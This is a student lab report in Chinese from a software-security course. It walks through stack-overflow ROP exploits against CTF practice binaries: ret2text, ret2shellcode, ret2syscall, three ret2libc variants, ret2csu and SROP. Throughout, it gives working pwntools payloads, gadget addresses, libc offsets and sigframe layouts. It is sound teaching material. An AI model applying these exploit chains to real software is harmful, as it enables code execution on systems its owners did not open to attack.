# 实验 2A：基于栈溢出的 ROP 利用（Linux / x86 与 x86-64）

| 项目 | 内容 |
|---|---|
| 课程 | 中国科学院大学《软件与系统安全》（2026 秋） |
| 姓名 / 学号 | 梁献中 / 202628015059042 |
| 实验 | 2A：基于栈溢出的 ROP 利用（Linux） |
| 开源仓库（Git · Public） | https://github.com/Seegin/UCAS-Security-EX2A-ROP |
| 演示视频 | 梁献中_202628015059042_ex2A_play.mp4 |
| 完成日期 | 2026 年 12 月 1 日 |

> 本报告中的所有地址、偏移与终端输出，均来自仓库内 exploit 在 `docker/Dockerfile` 构建的 Ubuntu 22.04 环境中的真实运行。`docs/evidence/` 保存了 8 个 exploit 的完整终端日志，报告里的终端图由这些日志直接渲染，未做人工改写。

## 1. 实验目标与完成情况

实验 2A 要求从**进程虚拟地址空间、ELF 装入、调用约定与保护机制**出发，理解并复现 CTF 中经典的栈溢出与 ROP 利用。给定 6 道基础题（ret2text、ret2shellcode、ret2syscall、ret2libc1/2/3），并从 ctf-wiki 的中级/高级 ROP 中任选一题完成 4 页以上的正文。本报告在完成全部 6 道基础题之外，**同时完成了中级的 ret2csu（level5）与高级的 SROP（smallest）**，两题各自都有完整的分析、调试与验证记录。

### 1.1 完成矩阵

| 序号 | 题目 | 架构 | 核心矛盾 | 采用技术 | 结果 |
|---|---|---|---|---|---|
| 01 | ret2text | i386 | 代码段已有 `system("/bin/sh")` | 覆盖返回地址跳到 `secure` 中间 | shell |
| 02 | ret2shellcode | i386 | 无 system，需自己放 shellcode | `printf` 泄露栈 + `gets` 写 shellcode 到栈 | shell |
| 03 | ret2syscall | i386（静态） | 无 PLT、无 system | `pop` 链 + `int 0x80` 手工 `execve` | shell |
| 04 | ret2libc1 | i386 | 有 system@plt 与 `/bin/sh` | 构造 cdecl 的 system 栈帧 | shell |
| 05 | ret2libc2 | i386 | 缺少 `/bin/sh` 字符串 | `gets(buf2)` + `system(buf2)` 两次调用 | shell |
| 06 | ret2libc3 | i386 | system 与字符串都不在 ELF 中 | `puts` 泄露 GOT → 计算 libc 基址 → 二次劫持 | shell |
| 07 | medium ret2csu | x86-64 | 无 `pop rdi/rsi/rdx` | `__libc_csu_init` 万能调用链 + 两轮利用 | shell |
| 08 | advanced SROP | x86-64（静态） | 只有 `read` 与 `ret`，无可写段 | SROP：伪造 sigframe + `rt_sigreturn` | shell |

### 1.2 环境与可复现性

| 组件 | 版本 / 说明 |
|---|---|
| 宿主内核 | Linux 6.6.87.2（WSL2），`randomize_va_space = 2`，ASLR 开启 |
| 靶机镜像 | Ubuntu 22.04.5 LTS，x86-64 |
| 32 位运行库 | `libc6-i386 2.35-0ubuntu3.18`，`/lib32/libc.so.6` |
| 64 位运行库 | glibc 2.35，`/lib/x86_64-linux-gnu/libc.so.6` |
| 工具 | pwntools、ROPgadget、GDB、strace、objdump/readelf、checksec |
| 复现方式 | `docker/build.sh` 构建 `rop-ex2a-env:latest`，再运行 `exploits/0X_*.py` |

环境被完整固化在 `docker/Dockerfile` 中：`libc6-i386` 提供 32 位加载器与 `/lib32`，`gcc-multilib` 供 `shellcraft` 汇编使用，`strace` 用于观察 `rt_sigreturn` 与 `execve`。这样无论判卷机器是 Ubuntu、WSL2 还是 macOS 上的 Docker，运行的都是同一套 glibc 与内核 ABI。

## 2. 背景与复用机制

### 2.1 栈帧、调用约定与“返回地址”

以 32 位 cdecl 为例，`call func` 等价于 `push NEXT_INS; jmp func`。进入函数后：

```asm
push ebp            ; 保存 caller 的帧指针
mov  ebp, esp       ; 建立 callee 的帧指针
sub  esp, N         ; 为局部变量分配空间
...
leave               ; mov esp, ebp; pop ebp
ret                 ; pop eip
```

因此，在 `main` 的 `leave; ret` 执行时，栈顶依次是：**保存的 ebp → 返回地址 → 调用者的栈帧**。只要 `gets` 之类的无界写能覆盖到返回地址，就能劫持控制流。64 位 SysV 的差别主要是：前 6 个整型参数用 `rdi, rsi, rdx, rcx, r8, r9` 传递，函数入口要求 `rsp ≡ 8 (mod 16)`（因为 `call` 压入了 8 字节返回地址）。

本实验反复遇到的两个“非教科书”细节，都来自调用约定的边界：

- `main` 的序言里有 `and esp, 0xfffffff0`，它会把 `esp` 向下对齐到 16 字节。于是**缓冲区到返回地址的距离取决于进入 `main` 时 `esp` 的模 16 余数**。同一个 `main`，第一次由 `__libc_start_main` 调用时是 112 字节；被 ROP 以 `ret` 重新进入时可能是 104 或 116 字节。第 3.6 节给出了完整公式与实测。
- 64 位下 `system()` 等 glibc 函数内部可能执行 `movaps`，要求入口 `rsp` 16 字节对齐。少一个或多一个 `ret` 都可能让 shell 在 `system` 内部崩溃，而不是在返回地址处崩溃。这是第 4 章“两个 ret”的由来。

### 2.2 PLT / GOT 与延迟绑定

ELF 的代码段不可写，但外部符号（如 `system`、`puts`）的地址要到加载时才确定。编译器为每次调用生成一个 PLT 桩：

```asm
puts@plt:
    jmp  DWORD PTR ds:0x804a018   ; GOT[puts]
    push 0x20                     ; reloc_index
    jmp  PLT0                     ; 交给动态链接器
```

第一次调用时，GOT 里还是 `puts@plt+6`（即 `push` 那条指令），于是跳到 `PLT0`，由 `_dl_runtime_resolve` 解析符号、把真实地址写回 GOT，再跳过去执行；此后再调用就只剩一条 `jmp`。这解释了 ret2libc3 的泄露点：**只要目标函数已经被调用过一次，它的 GOT 项里就是 libc 中的真实地址**，用 `puts(puts@got)` 把它打印出来，减去文件内偏移就得到 libc 基址。

![图 1：PLT/GOT 延迟绑定与 ret2libc3 的泄露点](assets/fig_plt_got.png)

### 2.3 保护机制与本实验的对应关系

| 保护 | 作用 | 本实验中的表现 |
|---|---|---|
| NX / DEP | 数据页不可执行 | 01、03–08 都开启；02 的栈是 `rwx`，但数据段仍是 `rw-` |
| Stack Canary | 在返回地址前插入 cookie | 8 题均未开启 |
| PIE | 代码/数据段随机基址 | 8 题均未开启，代码地址固定 |
| ASLR | 栈、堆、libc、mmap 随机化 | 全部开启，因此 02/06/08 需要信息泄露 |
| RELRO | 重定位表只读 | 均为 Partial RELRO，GOT 可写（06 的泄露依赖它） |

需要特别说明 **READ_IMPLIES_EXEC**。在较早的 Linux 上，若 ELF 的 `PT_GNU_STACK` 带执行位，内核会给进程打上 `READ_IMPLIES_EXEC` 个性，把所有可读映射也变成可执行；这正是课堂幻灯片里“`buf2` 所在段是 RWX”的历史背景。现代内核（本实验为 6.6）已经不再把该个性传播到 ELF 的文件映射：`02_ret2shellcode` 的 `[stack]` 是 `rwxp`，而 `0x0804a000` 的 `.bss` 是 `rw-p`。第 3.2 节保留了这个“课堂版”复现，并用 SIGSEGV 证明了假设失效，然后给出可在现代内核工作的栈上 shellcode 方案。

### 2.4 ROP 与 gadget

ROP 的核心是：既然数据段不能执行，就把控制流切回代码段中已有的、以 `ret` 结尾的短指令序列（gadget）。本实验用到的原语包括：

| 原语 | 典型指令 | 用途 |
|---|---|---|
| 设参 | `pop eax; ret`、`pop edx; pop ecx; pop ebx; ret` | 03 的 syscall 寄存器 |
| 平衡栈 | `pop ebx; ret` | 05 中弹掉 `gets` 的参数 |
| 间接调用 | `call [r12+rbx*8]` | 07 的 ret2csu |
| 对齐 | 单独的 `ret` | 07 中把 `rsp` 调整 8 字节 |
| 系统调用 | `int 0x80` / `syscall` | 03、08 |

`ret` 本身也是原语：每执行一次 `ret`，`rsp += 8`，所以“多塞一个 `ret`”就是最便宜的栈对齐手段。

### 2.5 SROP：把内核的 signal 恢复流程变成通用原语

信号发生时，内核会把用户态寄存器、信号掩码和 `ucontext` 压到用户栈上，形成 **Signal Frame**；信号处理函数返回后执行 `rt_sigreturn`（x86-64 系统调用号 15）恢复现场。关键在于：**内核并不记录这个 frame 是不是自己压的**，只要在 `syscall` 时 `rax=15`，它就会把当前栈上的内容当作 sigframe 来恢复所有寄存器，包括 `rip` 与 `rsp`。

因此，只要满足两个条件，就能用一次 `rt_sigreturn` 完成任意寄存器设置 + 任意系统调用：

1. 能控制栈上的一个完整 sigframe；
2. 能让 `rax=15` 并执行 `syscall`。

`read` 的返回值恰好是读入的字节数，所以“只发 15 字节”就能把 `rax` 精确设为 15。这是 `smallest` 唯一可用的“设值”手段，也是第 5 章全部三阶段的支点。

## 3. 基础 ROP 六题

### 3.1 ret2text：跳到 `secure` 的中间

`checksec`：Partial RELRO、无 Canary、NX、无 PIE。`main` 里 `gets(buf)` 存在溢出；`secure` 里有 `system("/bin/sh")`，但前面有一次 `rand()` 校验：

```asm
08048617  call rand@plt
0804861c  mov  [ebp-0xc], eax
08048632  mov  eax, [ebp-0x10]
08048635  cmp  eax, [ebp-0xc]
08048638  jne  08048646          ; 校验失败就跳过
0804863a  mov  dword ptr [esp], 0x8048763   ; "/bin/sh"
08048641  call system@plt
```

不必猜 `rand()`，直接把返回地址覆盖成 `0x0804863a`，从“装载参数”那条指令开始执行即可。`main` 的缓冲区在 `[esp+0x1c]`，用 cyclic 实测 `eip=0x62616164`，偏移 112：

```python
payload = flat(b"A" * 112, p32(0x0804863A))
```

![图 2：ret2text 真实运行（偏移 112，直接跳入 secure 的 system 调用）](assets/term_01_ret2text.png)

**要点**：ret2text 不是“跳到函数开头”，而是“跳到函数中已经准备好参数的那条指令”。理解 cdecl 的 `[esp]` 参数布局，比记住 `secure` 的地址更重要。

### 3.2 ret2shellcode：当 `buf2` 不再可执行

题目把 `gets(buf)` 的内容用 `strncpy(buf2, buf, 100)` 复制到全局 `buf2 = 0x0804a080`。`checksec` 显示 `GNU_STACK` 为 RWE（栈可执行），但没有 PIE、没有 Canary。课堂方案是：

```python
payload = shellcode.ljust(112, b"A") + p32(0x0804A080)
```

在本实验的 Ubuntu 22.04 / 内核 6.6 上，这个方案会 **SIGSEGV**。`/proc/<pid>/maps` 显示：

```text
0804a000-0804b000 rw-p  ...  ret2shellcode   <-- buf2 所在页，不可执行
ff8ae000-ff8cf000 rwxp  ...  [stack]         <-- 栈可执行
```

`READ_IMPLIES_EXEC` 只影响栈，不再让文件映射可执行；`personality(READ_IMPLIES_EXEC)` 包装器也无法改变这一点。因此，**“数据段可执行”是一个必须验证的环境假设，不能照抄**。我在仓库中保留了 `--naive-buf2` 开关，运行它会稳定得到：

```text
[!] lecture variant: jumping to buf2 (.bss).  Modern kernels map it rw-, expect SIGSEGV.
[*] Process ... stopped with exit code -11 (SIGSEGV)
[-] [ret2shellcode-naive] shell died / marker not received
```

**可在现代内核工作的方案**：利用程序自带的 `printf@plt` 与 `gets@plt`，先泄露栈地址，再把 shellcode 写到栈上执行。整个利用分两段，都从 `main` 的 `gets(buf)` 进入：

| 阶段 | 覆盖后的返回链 | 作用 |
|---|---|---|
| 1 | `gets(buf2)` → `pop ebx; ret` → `printf(buf2)` → `main` | 把 `"%p."×64` 写进 `buf2`，让 `printf` 打印栈上的指针 |
| 2 | `gets(A)` → `A` | 把 shellcode 写到泄露出来的栈地址 `A`，然后跳过去执行 |

关键代码：

```python
# stage 1: leak a writable stack address
stage1 = flat(b"A"*112, p32(GETS), p32(POP_EBX), p32(BUF2),
              p32(PRINTF), p32(MAIN), p32(BUF2))
p.sendline(stage1)
p.sendline(b"%p." * 64)
...
A = first_stack_pointer(leak)         # 0xff......

# stage 2: write shellcode to A and jump to it
stage2 = flat(b"A"*116, p32(GETS), p32(POP_EBX), p32(A), p32(A))
p.sendline(stage2)
p.sendline(shellcode)
```

这里有两个容易踩的坑：

- **栈指针里不能含 `0x0a`**。第 2 阶段的 payload 要经过 `gets`，而 `gets` 以换行结束；如果 `A` 的某个字节是 `0x0a`，payload 会被截断。代码里会过滤 `0x0a`，必要时重开进程重试（ASLR 会给出新的栈地址）。
- **第二次进入 `main` 的偏移不是 112**。`main` 用 `and esp, 0xfffffff0` 对齐，重新进入时 `esp` 的模 16 余数变了，缓冲区到返回地址的距离变成 116。下面 3.6 节给出统一公式。

![图 3：ret2shellcode 真实运行（先泄露栈，再把 shellcode 写到栈上）](assets/term_02_ret2shellcode.png)

**要点**：ret2shellcode 的“shellcode 放哪里”不是一个固定答案。现代内核下，`buf2` 不可执行，但**栈仍然可执行**；先用 `printf` 泄露栈地址，再用 `gets` 写 shellcode，就能在不依赖 `mprotect`/`ret2dlresolve` 的情况下完成利用。

### 3.3 ret2syscall：静态二进制里的 `execve`

`ret2syscall` 是静态链接的（`readelf -d` 没有 `DYNAMIC`），因此没有 PLT 可用；但它有完整的 libc 代码和大量 gadget。目标是手工构造：

```text
eax = 11 (execve)
ebx = &"/bin/sh"
ecx = 0 (argv)
edx = 0 (envp)
int 0x80
```

用 ROPgadget 找到：

| gadget | 地址 |
|---|---|
| `pop eax ; ret` | `0x080bb196` |
| `pop edx ; pop ecx ; pop ebx ; ret` | `0x0806eb90` |
| `int 0x80` | `0x08049421` |
| `"/bin/sh"` 字符串 | `0x080be408` |

链如下（偏移仍是 112）：

```python
rop = flat(
    POP_EAX, 11,
    POP_EDX_ECX_EBX, 0, 0, BIN_SH,
    INT_0X80,
)
payload = flat(b"A" * 112, rop)
```

`ebx` 也可以填全局变量 `shell` 的地址 `0x080ea068`，因为它存的就是 `0x080be408`；直接填字符串地址更直观。`execve` 成功后进程映像被替换，`int 0x80` 后面的字节不会再执行，所以不需要在链尾再补返回地址。

![图 4：ret2syscall 真实运行（pop 链 + int 0x80 执行 execve）](assets/term_03_ret2syscall.png)

**要点**：没有 libc 并不可怕；静态二进制里 `int 0x80` 与各种 `pop` 都在，只要能凑齐寄存器，就等价于“手工写一个系统调用”。

### 3.4 ret2libc1：第一次手动构造 `system` 的栈帧

`ret2libc1` 同时具备 `system@plt = 0x08048460` 与 `"/bin/sh" = 0x08048720`（`shell` 指针在 `0x0804a03c`）。`system` 不认识“我是被 `call` 进来的还是被 `ret` 进来的”，它只按 cdecl 读取 `[esp+4]` 作为参数。因此覆盖返回地址后，栈上要摆成：

```text
[main 返回地址] → system@plt
[占位返回地址]  → 0xdeadbeef
[参数]          → &"/bin/sh"
```

```python
payload = flat(b"A" * 112, p32(SYSTEM_PLT), p32(0xDEADBEEF), p32(BIN_SH))
```

`0xdeadbeef` 只是 `system` 的“假返回地址”；拿到 shell 后不会返回，但保留它可以让栈布局符合 cdecl，便于调试。

![图 5：ret2libc1 真实运行（system@plt + /bin/sh）](assets/term_04_ret2libc1.png)

### 3.5 ret2libc2：缺少字符串时，用 `gets` 自己写

`ret2libc2` 的二进制中没有 `/bin/sh`，但保留了 `gets@plt`、`system@plt`，以及全局 `buf2 = 0x0804a080`。思路是**重复利用两次函数调用**：

1. `gets(buf2)`：把字符串写到固定的 `.bss` 地址；
2. `system(buf2)`：用同一个地址作为参数。

`gets` 返回后，它的参数还留在栈上；需要一条 `pop ebx; ret`（`0x0804843d`）把参数弹掉，才能让 `system` 看到自己的参数：

```python
payload = flat(
    b"A" * 112,
    p32(GETS_PLT),      # gets(buf2)
    p32(POP_EBX),       # gets 返回后弹掉参数
    p32(BUF2),
    p32(SYSTEM_PLT),    # system(buf2)
    p32(0xDEADBEEF),
    p32(BUF2),
)
p.sendline(payload)
p.sendline(b"/bin/sh")  # 第二行输入被 gets 写入 buf2
```

栈的“两次弹栈”可以这样理解：`gets` 的 `ret` 弹出 `pop ebx` 的地址，`pop ebx` 又弹出 `gets` 的参数，随后 `ret` 弹出 `system` 的地址；此时 `esp` 正好指向 `system` 的假返回地址，`esp+4` 就是 `buf2`。

![图 6：ret2libc2 真实运行（gets(buf2) 写入字符串，再 system(buf2)）](assets/term_05_ret2libc2.png)

**备选方案**：也可以把 `"/bin/sh"` 写在溢出 payload 的末尾，然后让 `gets`/`system` 指向栈上的那块缓冲区；但那需要知道栈地址（ASLR 开启时不可行），所以固定地址的 `buf2` 是更稳的选择。

### 3.6 ret2libc3：泄露 GOT，计算 libc 基址

`ret2libc3` 既没有 `system`，也没有 `/bin/sh`。但 `main` 里仍然有 `gets`，且程序调用了 `puts`。利用 PLT/GOT 的延迟绑定：

```python
# stage 1: puts(puts@got) ; return to main
payload1 = flat(b"A"*112, p32(PUTS_PLT), p32(MAIN), p32(PUTS_GOT))
p.sendline(payload1)
puts_addr = u32(p.recvn(4))
libc_base = puts_addr - libc.symbols["puts"]

# stage 2: system("/bin/sh")
payload2 = flat(b"A"*OFFSET2,
                p32(libc_base + libc.symbols["system"]),
                p32(0xDEADBEEF),
                p32(libc_base + next(libc.search(b"/bin/sh"))))
p.sendline(payload2)
```

在本实验的 32 位 libc（2.35）中：`puts = 0x72810`、`system = 0x47cd0`、`/bin/sh = 0x1b90d5`。实测泄露 `puts@libc = 0xf7d85810`，得到 `libc_base = 0xf7d13000`（页对齐，说明偏移正确）。

#### 3.6.1 为什么第二次进入 `main` 的偏移会变？

`main` 的序言是：

```asm
push ebp
mov  ebp, esp
and  esp, 0xfffffff0
add  esp, 0xffffff80
lea  eax, [esp + 0x1c]      ; buf
```

设进入 `main` 时 `esp = E`，则 `ebp = E-4`，`buf = ((E-4) & ~15) - 128 + 0x1c`。返回地址在 `E`，所以：

```text
offset = E - buf = E - ((E-4) & ~15) + 100
```

| 进入方式 | `E mod 16` | `offset` | 出现位置 |
|---|---|---|---|
| `__libc_start_main` 的 `call` | 12 | 112 | 第一次溢出 |
| 经 `puts` 链返回 `main` | 4 | 104 | 06 的第二阶段 |
| 经 6 个 qword 的链返回 `main` | 0 | 116 | 02 的第二阶段 |

06 的第一阶段链是 `[puts][main][puts@got]`：`puts` 返回后 `esp = E+8`，所以 `E' ≡ 12+8 ≡ 4 (mod 16)`，偏移 104。02 的第一阶段链有 6 个 qword，`E' = E+20 ≡ 0`，偏移 116。这个现象用 cyclic 在第二次调用上实测确认，不能简单复用第一次的 112。

#### 3.6.2 如果拿不到靶机的 libc.so？

课堂幻灯片提出了这个问题：直接从本机“盗取” libc、查符号表，再减去偏移，看似美好，实则缺乏考验；真实靶机可能不提供 libc。常见的补救手段有三类：

- **libcSearcher / libc-database**：用 `puts`、`__libc_start_main` 等符号的**低 12 位**（页内偏移）做特征匹配，查表得到候选 libc；缺点是数据库覆盖不全，且同一 libc 的不同小版本可能冲突。
- **DynELF**：不依赖本地 libc 文件，反复利用任意地址读（如 `write`）去解析远程进程的动态符号表；缺点是交互次数多、对目标有“可读”要求。
- **符号特征 + 多符号验证**：先用一个泄露值缩小候选集，再用第二个符号（如 `__libc_start_main`）的泄露值做交叉验证。这正是本实验可以扩展的方向；在 06 中我们至少用“基址必须页对齐”做了自检。

本实验的判分环境提供了与靶机一致的 libc（`libc6-i386 2.35`），因此 06 直接使用 `/lib32/libc.so.6` 的偏移，并用页对齐断言防止“拿错 libc”。报告不把“本机 libc 一定等于靶机 libc”当作普遍真理。

![图 7：ret2libc3 真实运行（泄露 puts@got 后计算基址，再 system("/bin/sh")）](assets/term_06_ret2libc3.png)

## 4. 中级 ROP：ret2csu（level5）

### 4.1 题目与保护

`level5` 是 64 位、动态链接、无 PIE 的程序，关键代码只有两段：

```asm
0000000000400566 <vulnerable_function>:
  400566  push rbp
  400567  mov  rbp, rsp
  40056a  add  rsp, 0xffffffffffffff80   ; buf[128]
  40056e  lea  rax, [rbp-0x80]
  400572  mov  edx, 0x200                ; 512
  400577  mov  rsi, rax
  40057a  mov  edi, 0
  40057f  call read@plt
  400585  leave
  400586  ret
```

`checksec`：Partial RELRO、无 Canary、NX、无 PIE。缓冲区 128 字节，`read` 却允许 512 字节，偏移为 `0x80 + 8 = 136`。程序只导入了 `read` 与 `write`，**没有 `system`，也没有 `pop rdi/rsi/rdx`**；这正是 ctf-wiki “中级 ROP” 的典型设定：需要借助 `__libc_csu_init` 的“万能调用” gadget。

### 4.2 `__libc_csu_init` 的三段式 gadget

```asm
000000000040061a <__libc_csu_init+0x5a>:
  40061a  pop rbx
  40061b  pop rbp
  40061c  pop r12
  40061e  pop r13
  400620  pop r14
  400622  pop r15
  400624  ret

0000000000400600 <__libc_csu_init+0x40>:
  400600  mov rdx, r13
  400603  mov rsi, r14
  400606  mov edi, r15d
  400609  call qword ptr [r12 + rbx*8]
  40060d  add rbx, 1
  400611  cmp rbx, rbp
  400614  jne 0x400600
  400616  add rsp, 8
  40061a  pop rbx
  ...     ; pop rbp, r12, r13, r14, r15
  400624  ret
```

要让它“只调用一次”，取 `rbx = 0`、`rbp = 1`：`call` 之后 `rbx` 自增为 1，与 `rbp` 相等，循环退出，落到 `0x400616` 的弹栈复位。于是**一次调用可以设置 `rdi/rsi/rdx` 并调用内存中的任意函数指针**（`[r12+rbx*8]`）。由于 GOT 项里存的就是函数的真实地址，`r12 = write@got` 就等价于“调用 `write`”。

![图 8：ret2csu 的一次调用布局与两轮利用](assets/fig_ret2csu.png)

### 4.3 第一轮：泄露 libc

第一轮调用 `write(1, write@got, 8)`：

| 位置 | 值 | 含义 |
|---|---|---|
| `rbp-0x88` | `A × 136` | 填充到返回地址 |
| +0 | `0x40061a` | `pop rbx; pop rbp; ...; ret` |
| +8 | `0` | `rbx` |
| +16 | `1` | `rbp` |
| +24 | `write@got = 0x601018` | `r12`，`call [r12]` |
| +32 | `8` | `r13 → rdx` |
| +40 | `write@got` | `r14 → rsi` |
| +48 | `1` | `r15 → edi` |
| +56 | `0x400600` | 调用 body |
| +64 | `JUNKJUNK` | `add rsp, 8` 消耗 |
| +72…+112 | 6 个占位 | `rbx, rbp, r12..r15` 弹出 |
| +120 | `main = 0x400587` | 泄露后重新开始 |

运行后 `write` 输出 8 字节，`u64` 得到 `write@libc`；减去 64 位 libc 的 `write = 0x114940`，得到基址。实测：

```text
[+] write@libc = 0x700581304940
[+] libc base  = 0x7005811f0000
```

### 4.4 第二轮：把 `"/bin/sh"` 写进 `.bss`，再调用 `system`

第二轮同样用 ret2csu，但这次调用 `read(0, bss, 0x100)`，把字符串写到 `0x601040`。`read` 返回后，链转入 libc 的 `pop rdi; ret`（`0x2a3e5`），把 `bss` 作为参数，再跳到 `system`：

```python
stage2 = flat(
    b"A" * 136,
    csu_call(READ_GOT, 0x100, BSS, 0, libc_ret),  # read(0, bss, 0x100)
    libc_ret,         # 再一个 ret：对齐
    pop_rdi,          # pop rdi ; ret
    BSS,              # rdi = bss
    system,           # system("/bin/sh")
    0,
)
p.send(stage2)
p.send(b"/bin/sh\x00")
```

### 4.5 为什么需要两个 `ret`？

glibc 2.35 的 `system()` 内部会执行 `movaps`，要求进入时 `rsp ≡ 8 (mod 16)`。在 `vulnerable_function` 的 `leave; ret` 之后，按上面的链计算，`system` 入口的 `rsp` 原本是 `0 (mod 16)`；**两个 `ret` 一共把 `rsp` 抬高 16 字节，使它变成 `8 (mod 16)`**，`system` 才不会在 `movaps` 上 SIGSEGV。这个 bug 的迷惑之处在于：栈布局、`read`、`pop rdi` 都正确，崩溃却发生在 libc 内部。定位方法是逐个 `ret` 数量做 A/B 测试（0、1、2、3 个），只有偶数个 ret 的版本能稳定拿到 shell；最终选两个。

### 4.6 结果、局限与对比

![图 9：ret2csu 真实运行（泄露 write，read 写 bss，system 起 shell）](assets/term_07_ret2csu.png)

与“直接 ret2libc”相比，ret2csu 的适用条件是：

- 程序里存在 `__libc_csu_init`（glibc 2.34 之前的常见产物），并且有 `read`/`write` 等可用于泄露与写内存的函数；
- 程序没有 `pop rdi` 等现代 gadget；
- 目标函数指针必须**已经存在于内存中**（GOT 项、函数指针表、或我们刚写进 `.bss` 的地址），因为 `call [r12+rbx*8]` 是间接调用；
- `mov edi, r15d` 只写 32 位，所以 `rdi` 参数必须落在低 4GB；对本实验的 `.bss` 没问题，但不能用它传一个高地址的 libc 字符串。

这也解释了为什么第二轮要在 `.bss` 里放 `"/bin/sh"`：`rdi` 只需要一个 32 位可表示的地址，而字符串内容可以任意长。

## 5. 高级 ROP：SROP on `smallest`

### 5.1 题目：268 字节的 ELF

`smallest` 是 64 位、静态、stripped 的 ELF，整个 `.text` 只有 17 字节：

```asm
00000000004000b0 <.text>:
  4000b0  xor rax, rax
  4000b3  mov edx, 0x400
  4000b8  mov rsi, rsp
  4000bb  mov rdi, rax
  4000be  syscall
  4000c0  ret
```

程序头只有两个：一个 `R E` 的 LOAD（`0x400000`，文件大小 0xc1），一个 `RW` 的 GNU_STACK。**没有可写段**，没有 libc，没有 `pop`，唯一的 gadget 是 `syscall` 与 `ret`。`checksec`：NX、无 PIE、No RELRO。常规的 ret2libc/ret2csu 都无从谈起。

### 5.2 为什么 SROP 是唯一出路

初始的 `read(0, rsp, 0x400)` 把 0x400 字节读到当前栈顶，然后 `ret`。`rax` 在 `read` 返回后等于读入字节数，这给了我们唯一的“设值”能力：

- 读 15 字节 → `rax = 15` → 下一条 `syscall` 就是 `rt_sigreturn`；
- `rt_sigreturn` 从 `rsp` 指向的内存恢复所有寄存器，包括 `rip`、`rsp`、`rdi`、`rsi`、`rdx`、`rax`。

只要能在栈上放一个完整的 sigframe，就能执行**任意一次系统调用**。`execve("/bin/sh", argv, 0)` 需要三样东西：`rax=59`、`rdi=字符串地址`、`rsi=argv`；这些都能由 frame 提供。

![图 10：SROP 的三阶段流程](assets/fig_srop.png)

### 5.3 阶段 0：泄露栈地址

ASLR 开启时栈地址未知，而 frame 必须放在一个我们**能再次写入**的地址上。`smallest` 没有 `write@plt`，但可以把 `rax` 设为 1（`write` 的系统调用号）并跳到 `0x4000b3`（跳过 `xor rax, rax`）：

1. 第一次 `read` 读到 3 个 `START`（24 字节）；
2. `ret` 回到 `START`，再次 `read` 到 `S+8`；这时只发 1 个字节 `0xb3`，它覆盖 `S+8` 处 `p64(START)` 的最低字节：`0x4000b0 → 0x4000b3`；
3. `rax=1`，程序执行 `write(1, S+16, 0x400)`，把栈上的 `envp[0]` 等指针打印出来；
4. 取 `envp[0]`，减去 `0x200` 得到一个更低、但仍可写的栈地址 `A`（避免写到栈顶之外）。

这一步的巧妙之处是：**不需要 `pop rax`，用 `read` 的返回值就能设置系统调用号**；`ret` 的目标地址也可以只改最低字节。

#### 5.3.1 为什么选 `envp[0] - 0x200`

泄露出来的 `envp[0]` 指向初始栈上的环境字符串，位置靠近栈顶。直接把 frame 写在 `envp[0]` 处有两个风险：一是字符串本身可能很短，0x400 字节的写入会越过栈顶映射；二是会覆盖 `argv/envp` 字符串区，虽然本进程不再需要它们，但越界写会直接 SIGSEGV。减去 `0x200` 后，`A` 落在栈映射内部、仍低于当前 `rsp` 所指向的活动栈帧，既不会踩到正在使用的栈，又保证 `A + 0x400` 不越过栈顶。这个“留余量”的选择是 SROP 能从“偶尔成功”变成“稳定成功”的关键之一。

### 5.4 阶段 1：第一次 `rt_sigreturn`，把数据读到一个已知地址

在 `S+24` 处写入 `p64(START) + b"\x00"*8 + bytes(frame1)`，再发 15 字节的 `p64(SYSCALL) + b"\x00"*7`：

- `read` 返回 15，`rax=15`；
- `ret` 弹出 `p64(SYSCALL)`，执行 `rt_sigreturn`；
- 内核从 `S+40` 读取 `frame1`，恢复寄存器后跳回 `0x4000be`；
- `frame1` 设置 `rax=0 (read)`、`rdi=0`、`rsi=A`、`rdx=0x400`、`rsp=A`、`rip=0x4000be`，于是执行 `read(0, A, 0x400)`。

这一步把“下一次写入”落到**已知地址 A**，为第二帧铺路。

#### 5.4.1 15 字节与 `rax` 的对应关系

| 发送给 `read` 的字节数 | `read` 返回后的 `rax` | 下一条 `syscall` 的含义 |
|---|---|---|
| 0 | 0 | `read`（会继续阻塞） |
| 1 | 1 | `write` |
| 15 | 15 | `rt_sigreturn` |
| 59 | 59 | `execve`（但无法同时把 frame 放好） |

`read` 的返回值是“实际读到的字节数”，不是请求的 0x400；这就是为什么必须**精确发送 15 字节**，而不是发一个 0x400 的 payload 让 `rax` 变成 0x400。为了做到这一点，每次触发 `rt_sigreturn` 前都单独 `send` 15 字节，并在两次发送之间留出短暂 sleep，避免前一个 `read` 把后一个 trigger 一起吞掉。这个时序细节在本实验的 `08_advanced_srop.py` 中用 `time.sleep` 固定下来；如果去掉，`read` 的合并会让 `rax` 不再是 15，SROP 直接失效。

### 5.5 阶段 2：第二次 `rt_sigreturn`，`execve("/bin/sh")`

在 `A` 处写入：

```text
[p64(START)] [8 字节占位] [304 字节 frame2] ["/bin/sh\0"] [argv 数组]
```

再发 15 字节触发第二次 `rt_sigreturn`。`frame2` 设置 `rax=59`、`rdi=A+0x140`、`rsi=A+0x148`、`rdx=0`、`rip=SYSCALL`。这里有两个尺寸细节：

- **pwntools 的 amd64 `SigreturnFrame` 是 304 字节**，不是直觉上的 248 字节。若把 `"/bin/sh"` 手写在一个“看起来足够大”的偏移（例如 0x120），字符串会落在 frame 内部，`rdi` 指向的其实是 0，`execve` 得到空串。`strace` 的原始记录是 `execve("", NULL, NULL) = -1 ENOENT`，这是定位该 bug 的关键证据。
- 正确的偏移是 `16 + len(bytes(frame2)) = 16 + 304 = 0x140`；`argv` 放在 `0x148`。最终 `strace` 显示 `execve("/bin/sh", ...)` 成功，`/proc/<pid>/comm` 变为 `sh`。

关于 `argv`：本环境实测 `rsi=0` 也能启动 dash；但显式构造 `argv = [&"/bin/sh", NULL]` 更符合 POSIX 习惯，也避免不同 shell/libc 在 `argc=0` 时的边界差异。最终版本使用显式 `argv`。

#### 5.5.1 两个 frame 的关键字段

| 字段 | frame1 | frame2 | 说明 |
|---|---|---|---|
| `rax` | 0（`read`） | 59（`execve`） | 系统调用号 |
| `rdi` | 0（stdin） | `A + 0x140` | frame2 指向 `"/bin/sh"` |
| `rsi` | `A` | `A + 0x148` | frame1 的读缓冲区；frame2 的 `argv` |
| `rdx` | 0x400 | 0 | 读取长度 / `envp` |
| `rsp` | `A` | `A` | `rt_sigreturn` 返回后的栈指针 |
| `rip` | `0x4000be` | `0x4000be` | 回到 `syscall` 指令 |
| `uc_flags` | 0 | 0 | 被 15 字节 trigger 的 7 个零字节覆盖，仍为 0 |

